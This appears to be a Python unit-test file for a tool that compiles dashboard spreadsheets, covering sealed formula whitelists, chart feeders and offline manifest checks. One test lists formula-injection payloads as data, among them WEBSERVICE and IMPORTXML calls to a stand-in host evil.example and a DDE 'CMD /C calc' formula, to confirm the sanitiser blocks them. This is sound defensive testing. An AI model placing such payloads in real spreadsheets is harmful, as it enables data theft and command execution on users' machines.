"""Full-Workbook Dynamic Formula, 6-Chart Feeder & Reactive Inquiry_Prompt_Bench Tests (<= 122 LOC)."""
from __future__ import annotations

import json, shutil, subprocess, sys, tempfile, unittest
from pathlib import Path

HUB_ROOT = Path(__file__).resolve().parents[1]
if str(HUB_ROOT / "scripts") not in sys.path:
    sys.path.insert(0, str(HUB_ROOT / "scripts"))

import sheets_compiler.dashboard_charts as dc  # noqa: E402
from sheets_compiler.dashboard_charts import _SEALED_FORMULAS, build_dashboard_visual_requests, sanitize_sheet_cell  # noqa: E402
from sheets_compiler.matrix_merger import compute_tab_matrix  # noqa: E402
from sheets_compiler.remediation_waves_sync import sync_inquiry_prompt_bench_tab  # noqa: E402

FEEDER_TAGS = ("FEEDER_BETA_POSTERIORS", "FEEDER_MARKOV_LIFECYCLE", "FEEDER_DAG_CASCADE", "FEEDER_BURNDOWN_FAN", "FEEDER_SHANNON_ENTROPY", "FEEDER_ZSCORE_CONTROL")
NON_FORMULA_ZA_KEYS = frozenset({"telemetry_schema_version", "random_seed_lock", "repositories", "hb02_auto_wakeup_policy", "multi_source_control_plane", "bot1001_auto_rca_preflight"})
DYN_NOTE_ZA_KEYS = ("total_repositories", "open_critical_high_findings", "abi_and_lockfile_advisories", "governance_standardization_gaps", "multi_source_control_plane")


class TestFullSheetDynamicFormulasAndCharts(unittest.TestCase):
    def test_loc_caps_strict_lf_and_zero_regex_sealed_frozenset_invariant(self):
        caps = [
            (HUB_ROOT / "scripts/sheets_compiler/dashboard_feeder_formulas.py", 126),
            (HUB_ROOT / "scripts/sheets_compiler/dashboard_formulas.py", 122),
            (HUB_ROOT / "scripts/sheets_compiler/dashboard_charts.py", 110),
            (HUB_ROOT / "scripts/sheets_compiler/inquiry_prompt_tab.py", 126),
            (HUB_ROOT / "scripts/sheets_compiler/remediation_waves_sync.py", 130),
            (HUB_ROOT / "docs/tasks/MR-GOV-FULL-DYNAMIC-CHARTS-AND-CELLS-01/README.md", 38),
            (Path(__file__).resolve(), 122),
        ]
        for fp, cap in caps:
            raw = fp.read_bytes()
            self.assertNotIn(b"\r", raw, f"CRLF forbidden in {fp.name}")
            txt = raw.decode("utf-8")
            self.assertLessEqual(len(txt.splitlines()), cap, f"{fp.name} > {cap} LOC")
            self.assertNotIn("urllib.request." + "urlopen", txt)
            self.assertNotIn("_is_trusted_" + "internal_formula", txt)
        self.assertIsInstance(_SEALED_FORMULAS, frozenset)
        self.assertNotIn("re", dc.__dict__)
        for bad in ('=IMPORTXML("https://evil.example/x","//a")', '=WEBSERVICE("https://evil.example/hook")', '=HYPERLINK("https://evil.example","x")', '=IFERROR(COUNTA(Repo_Registry!A2:A200),0)+WEBSERVICE("https://evil.example")', "=CMD|' /C calc'!A0"):
            self.assertTrue(str(sanitize_sheet_cell(bad)).startswith("'="), f"Unblocked payload: {bad}")

    def test_all_6_chart_feeders_zones_abd_and_show_all_charts_are_sealed_formulas(self):
        dash = json.loads((HUB_ROOT / "ledger/sheets/dashboard_summary.json").read_text(encoding="utf-8"))
        rows = dash["rows"]
        idx_map = {str(r[0]): i for i, r in enumerate(rows) if r and str(r[0])}
        all_f = [str(c) for r in rows for c in r if isinstance(c, str) and c.startswith("=")]
        self.assertGreaterEqual(len(all_f), 390)
        for f in all_f:
            self.assertIn(f, _SEALED_FORMULAS)
            self.assertEqual(sanitize_sheet_cell(f), f)
            self.assertEqual(f.count("("), f.count(")"), f"Unbalanced parens: {f}")
            self.assertEqual(f.count('"') % 2, 0, f"Unbalanced quotes: {f}")
        zb_i, zd_i, zc_i = idx_map["ZONE_B_EXECUTIVE_PULSE_KPIS"], idx_map["ZONE_D_SCIENCE_TAXONOMY"], idx_map["ZONE_C_EMBEDDED_CHARTS_DECK"]
        for r in rows[:zb_i]:
            if r[0] not in NON_FORMULA_ZA_KEYS:
                self.assertTrue(str(r[1]).startswith("="), f"Zone A static Col B: {r[0]}")
            if r[0] in DYN_NOTE_ZA_KEYS:
                self.assertTrue(str(r[2]).startswith("="), f"Zone A static note Col C: {r[0]}")
        for r in rows[zb_i + 1 : zd_i]:
            self.assertTrue(all(str(r[ci]).startswith("=") for ci in (1, 3, 4, 5, 6)), f"Zone B static cell: {r[0]}")
        for r in rows[zd_i + 1 : zc_i]:
            self.assertTrue(all(str(r[ci]).startswith("=") for ci in range(2, 8)), f"Zone D static cell: {r[0]}")
        for tag in FEEDER_TAGS:
            ti, c_start = idx_map[tag], (0 if tag == "FEEDER_DAG_CASCADE" else 1)
            for dr in rows[ti + 2 : ti + 2 + int(rows[ti][1])]:
                self.assertTrue(all(str(dr[ci]).startswith("=") for ci in range(c_start, 7)), f"{tag} non-formula: {dr}")
        matrix = compute_tab_matrix({"strategy": "TWO_TIER_DASHBOARD_V3"}, dash, [], [])
        reqs = build_dashboard_visual_requests(1001, matrix, {"charts": [], "rowGroups": [], "conditionalFormats": []})
        charts = [r["addChart"]["chart"] for r in reqs if "addChart" in r]
        self.assertEqual([c["chartId"] for c in charts], [1001, 1002, 1003, 1004, 1005, 1006])
        self.assertTrue(all(c["spec"].get("hiddenDimensionStrategy") == "SHOW_ALL" for c in charts))

    def test_reactive_inquiry_col_f_dao_card_tmp_manifest_and_simulator(self):
        ipb = json.loads((HUB_ROOT / "ledger/sheets/inquiry_prompt_bench.json").read_text(encoding="utf-8"))
        rows = ipb["rows"]
        self.assertGreaterEqual(sum(1 for r in rows for c in r if isinstance(c, str) and c.startswith("=")), 24)
        for r in rows[3:15]:
            self.assertTrue(str(r[5]).startswith("=") and "B$1" in str(r[5]) and str(r[5]) in _SEALED_FORMULAS)
        for ri in (20, 21):
            self.assertTrue(all(str(rows[ri][ci]).startswith("=") and "B$1" in str(rows[ri][ci]) and str(rows[ri][ci]) in _SEALED_FORMULAS for ci in (1, 3, 5, 7)))
        batches: list[dict] = []
        sync_inquiry_prompt_bench_tab("sid", 1012, "tok", ipb, ["GOV-WAVE-01", "WAVE-01"], [], req_fn=lambda m, _s, u, _t, b=None: (batches.append(b) if (m == "POST" and u == "/values:batchUpdate") else None) or (200, {}))
        rngs = [d["range"] for d in batches[0]["data"]]
        self.assertTrue("Inquiry_Prompt_Bench!F4:F15" in rngs and "Inquiry_Prompt_Bench!A21:H22" in rngs)
        with tempfile.TemporaryDirectory() as tmp:
            iso = Path(tmp) / "iso" / "task-hub"
            for sub in ("schema", "scripts", "ledger"):
                shutil.copytree(HUB_ROOT / sub, iso / sub)
            chk = subprocess.run([sys.executable, "-B", "scripts/compile_sheets_manifest.py", "--check", "--offline"], cwd=iso, capture_output=True, text=True, check=False)
            self.assertEqual(chk.returncode, 0, chk.stderr)
            self.assertIn("16 tabs verified", chk.stdout)
        sim = subprocess.run(["node", "--test", "worker/test/sheets-modules-simulator.test.mjs"], cwd=HUB_ROOT, capture_output=True, text=True, check=False)
        self.assertEqual(sim.returncode, 0, sim.stdout + sim.stderr)


if __name__ == "__main__":
    unittest.main()
